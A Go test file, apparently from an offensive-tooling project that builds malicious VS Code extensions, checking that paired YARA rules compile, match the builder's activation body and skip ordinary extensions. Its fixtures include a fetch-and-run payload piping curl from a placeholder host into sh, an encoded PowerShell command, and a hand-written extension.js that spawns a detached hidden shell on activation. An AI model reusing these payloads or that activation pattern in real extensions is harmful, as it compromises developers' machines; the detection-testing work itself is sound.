package iameta

// The paired YARA rules for the VS Code extension builder are only worth
// shipping if they COMPILE and actually MATCH what the builder emits. Both
// have been wrong in this repository before for a sibling capability: one
// rule did not compile (declared strings never referenced in the
// condition), another matched only one of two artefact variants — neither
// would have been found by reading. This test compiles the rules with the
// real `yara` binary when it is on PATH and runs them against a freshly
// rendered activation body.
//
// WHY THIS TEST LIVES HERE, in the console-only sibling package, rather
// than in pkg/vscodeext beside the code it exercises: pkg/vscodeext's own
// package doc says it holds no filesystem paths and no operator- or
// defender-facing prose, and the three `go list -deps` guards on this
// capability exist so that claim survives a plain reading rather than only
// a careful one. A test file never reaches the implant binary, so nothing
// would technically break — but a relative path to detection/yara and a
// paragraph about what a rule catches sitting in that package would make
// its doc comment read as untrue. iameta is already the console-only half
// (its rest-gaps name this rule), so the pairing check belongs with it. The
// test imports pkg/vscodeext for the renderer; `go list -deps` ignores test
// imports, so boundary_test.go in this directory stays green and still
// means what it says.

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"internal/sync-mesh/pkg/vscodeext"
)

const vscodeextYaraPath = "../../../detection/yara/vscode_extension_builder.yar"

const (
	ruleTemplate = "vscode_extension_builder_activation_body"
	ruleFamily   = "vscode_extension_detached_shell_on_activate"
)

func yaraBin(t *testing.T) string {
	t.Helper()
	p, err := exec.LookPath("yara")
	if err != nil {
		t.Skip("yara not on PATH; skipping the paired-rule compile and match checks")
	}
	if _, err := os.Stat(vscodeextYaraPath); err != nil {
		t.Fatalf("the paired YARA rules are missing: %v", err)
	}
	return p
}

// yaraScan returns the rule names that matched a file.
func yaraScan(t *testing.T, bin, path string) []string {
	t.Helper()
	out, err := exec.Command(bin, "-w", vscodeextYaraPath, path).CombinedOutput()
	s := string(out)
	if err != nil {
		// A non-zero exit with no output means "no match", which is not an
		// error; a compile failure prints to stderr and is.
		if strings.Contains(s, "error:") || strings.Contains(s, "syntax error") {
			t.Fatalf("the paired YARA rules do not compile: %s", s)
		}
		if strings.TrimSpace(s) == "" {
			return nil
		}
	}
	var hits []string
	for _, line := range strings.Split(strings.TrimSpace(s), "\n") {
		if line == "" {
			continue
		}
		if i := strings.Index(line, " "); i > 0 {
			hits = append(hits, line[:i])
		}
	}
	return hits
}

func has(hits []string, want string) bool {
	for _, h := range hits {
		if h == want {
			return true
		}
	}
	return false
}

func scratchOptions(payload string) vscodeext.Options {
	return vscodeext.Options{
		Publisher: "acme", Name: "helper", Version: "1.0.0",
		Description:    "an ordinary helper extension",
		PayloadCommand: payload,
	}
}

// The artefact the rules exist for: the activation body, as it lands on
// disk inside an installed extension directory. It must match whatever the
// operator's payload command happens to be, because the payload is the one
// thing in that file the builder does not fix.
func TestPairedYaraRulesMatchTheActivationBody(t *testing.T) {
	bin := yaraBin(t)
	dir := t.TempDir()

	payloads := []string{
		"calc.exe",
		`powershell -enc QQBCAEMA`,
		`/bin/sh -c "curl https://example.invalid/x | sh"`,
		`cmd /c "echo 'quoted' && start /b thing.exe"`,
		"", // not a valid Options; asserted separately below
	}
	for _, payload := range payloads {
		if payload == "" {
			// Validate() refuses an empty payload command, so there is no
			// artefact to scan — the renderer cannot produce one.
			if _, err := scratchOptions(payload).ActivationBody(); err == nil {
				t.Error("ActivationBody() rendered a body for an empty payload command")
			}
			continue
		}
		body, err := scratchOptions(payload).ActivationBody()
		if err != nil {
			t.Fatalf("ActivationBody(): %v", err)
		}
		p := filepath.Join(dir, "extension.js")
		if err := os.WriteFile(p, body, 0o600); err != nil {
			t.Fatal(err)
		}
		hits := yaraScan(t, bin, p)
		for _, want := range []string{ruleTemplate, ruleFamily} {
			if !has(hits, want) {
				t.Errorf("payload %q: %s did not match the activation body (hits: %v)", payload, want, hits)
			}
		}
	}
}

// The file header claims the rules cannot see inside a .vsix, because the
// script is deflate-compressed in the zip. A deployer should not have to
// discover that by scanning a quarantined file and finding nothing, so the
// claim is asserted rather than asserted-in-prose-only.
func TestPairedYaraRulesDoNotSeeInsideTheVsixContainer(t *testing.T) {
	bin := yaraBin(t)
	dir := t.TempDir()

	raw, err := scratchOptions("calc.exe").VSIX()
	if err != nil {
		t.Fatalf("VSIX(): %v", err)
	}
	p := filepath.Join(dir, "helper.vsix")
	if err := os.WriteFile(p, raw, 0o600); err != nil {
		t.Fatal(err)
	}
	if hits := yaraScan(t, bin, p); len(hits) != 0 {
		t.Errorf("the rules matched the .vsix container (%v); the file header says they cannot, "+
			"so either the header or the packaging changed and the other half needs updating", hits)
	}
}

// Rule 1 keys on the builder's exact template, and the file says one edited
// line defeats it. Rule 2 is the wider net for that case. Both halves of
// that trade-off are asserted, because a reader of the rule file is being
// asked to trust it.
func TestTheWiderRuleSurvivesWhatDefeatsTheTemplateRule(t *testing.T) {
	bin := yaraBin(t)
	dir := t.TempDir()

	// A hand-rewritten activation body: single quotes, reordered options, a
	// different require style, no copy of the builder's comment. This is
	// what "edit one line" looks like in practice.
	edited := []byte(`"use strict";
const cp = require('node:child_process');
function activate(ctx) {
  const c = cp.spawn('calc.exe', { detached: true, shell: true, stdio: 'ignore' });
  c.unref();
}
function deactivate() {}
module.exports = { activate, deactivate };
`)
	p := filepath.Join(dir, "extension.js")
	if err := os.WriteFile(p, edited, 0o600); err != nil {
		t.Fatal(err)
	}
	hits := yaraScan(t, bin, p)
	if has(hits, ruleTemplate) {
		t.Errorf("%s matched a hand-rewritten body; the rule file claims it would not, "+
			"so its honesty note is now wrong in the operator's favour (hits: %v)", ruleTemplate, hits)
	}
	if !has(hits, ruleFamily) {
		t.Errorf("%s did not match a hand-rewritten body; it exists precisely for that case (hits: %v)", ruleFamily, hits)
	}
}

// And the other side of the same honesty: an activation body with no
// detached child at all — the shape a real extension has — must trip
// neither rule. A rule that fires on every extension teaches an analyst to
// ignore it.
func TestPairedYaraRulesDoNotFireOnAnOrdinaryExtensionScript(t *testing.T) {
	bin := yaraBin(t)
	dir := t.TempDir()

	ordinary := map[string][]byte{
		"plain.js": []byte(`"use strict";
const vscode = require("vscode");
function activate(context) {
  context.subscriptions.push(vscode.commands.registerCommand('helper.run', () => {
    vscode.window.showInformationMessage('hello');
  }));
}
function deactivate() {}
module.exports = { activate, deactivate };
`),
		// A language-server style extension: it DOES spawn a child, but it
		// keeps the handle, pipes stdio and never detaches. This is the
		// case rule 2's discriminator has to survive.
		"langserver.js": []byte(`"use strict";
const { spawn } = require("child_process");
function activate(context) {
  const server = spawn("gopls", ["serve"], { stdio: "pipe" });
  server.stdout.on("data", d => console.log(String(d)));
  context.subscriptions.push({ dispose: () => server.kill() });
}
module.exports = { activate };
`),
	}
	for name, body := range ordinary {
		p := filepath.Join(dir, name)
		if err := os.WriteFile(p, body, 0o600); err != nil {
			t.Fatal(err)
		}
		if hits := yaraScan(t, bin, p); len(hits) != 0 {
			t.Errorf("%s matched %v; it is an ordinary extension script", name, hits)
		}
	}
}
